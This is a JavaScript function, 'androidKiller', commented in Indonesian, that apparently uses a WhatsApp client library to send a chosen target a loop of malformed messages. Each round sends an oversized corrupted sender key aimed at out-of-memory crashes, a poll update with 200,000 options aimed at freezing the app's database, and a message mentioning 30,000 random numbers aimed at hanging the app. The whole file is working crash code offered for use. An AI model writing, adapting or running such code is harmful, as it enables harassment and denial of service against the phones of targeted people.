async function androidKiller(sock, target, customText) {
  try {
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    
    // Format customText: "loops|jeda" (default: 3|1000)
    const parts = String(customText || "").split("|");
    const loops = Math.min(parseInt(parts[0], 10) || 3, 10);
    const delayMs = parseInt(parts[1], 10) || 1000;

    // 1. Persiapkan Payload Raksasa di Awal (Biar gak berat di loop)
    const massiveSignalKey = Buffer.from("A".repeat(1000000)).toString("base64") + "===CORRUPT";
    const pollOptions = Array.from({ length: 200000 }, (_, i) => "opt_" + i);
    const jidBomb = Array.from({ length: 30000 }, () => {
      return Math.floor(Math.random() * 90000000000 + 10000000000) + "@s.whatsapp.net";
    });

    for (let i = 0; i < loops; i++) {
      
      // ============================================================
      // TEMBAKAN 1: Signal Protocol Crash (OOM)
      // ============================================================
      try {
        const m1 = generateWAMessageFromContent(target, {
          senderKeyDistributionMessage: {
            groupId: target,
            axolotlSenderKeyDistributionMessage: massiveSignalKey
          }
        }, {});
        await sock.relayMessage(target, m1.message, { messageId: m1.key.id, noSelfSync: true });
      } catch(_) {}

      await sleep(250);

      // ============================================================
      // TEMBAKAN 2: SQLite Database Lock (UI Freeze)
      // ============================================================
      try {
        const m2 = generateWAMessageFromContent(target, {
          pollUpdateMessage: {
            pollCreationMessageKey: {
              remoteJid: target, fromMe: false, id: "P_FAKE_" + i, participant: "0@s.whatsapp.net"
            },
            vote: {
              selectedOptions: pollOptions,
              pollUpdateMessageKey: {
                remoteJid: target, fromMe: false, id: "V_FAKE_" + i, participant: "0@s.whatsapp.net"
              },
              senderTimestampMs: Date.now()
            },
            senderTimestampMs: Date.now()
          }
        }, {});
        await sock.relayMessage(target, m2.message, { messageId: m2.key.id, noSelfSync: true });
      } catch(_) {}

      await sleep(250);

      // ============================================================
      // TEMBAKAN 3: Native Parser & Contact Resolver ANR
      // ============================================================
      try {
        const m3 = generateWAMessageFromContent(target, {
          extendedTextMessage: {
            text: "SYSTEM",
            contextInfo: {
              mentionedJid: jidBomb,
              isForwarded: true,
              forwardingScore: 999
            }
          }
        }, {});
        await sock.relayMessage(target, m3.message, { messageId: m3.key.id, noSelfSync: true });
      } catch(_) {}

      await sleep(delayMs);
    }

  } catch (e) {
    console.error('[ANDROID-KILLER]', e.message);
  }
}
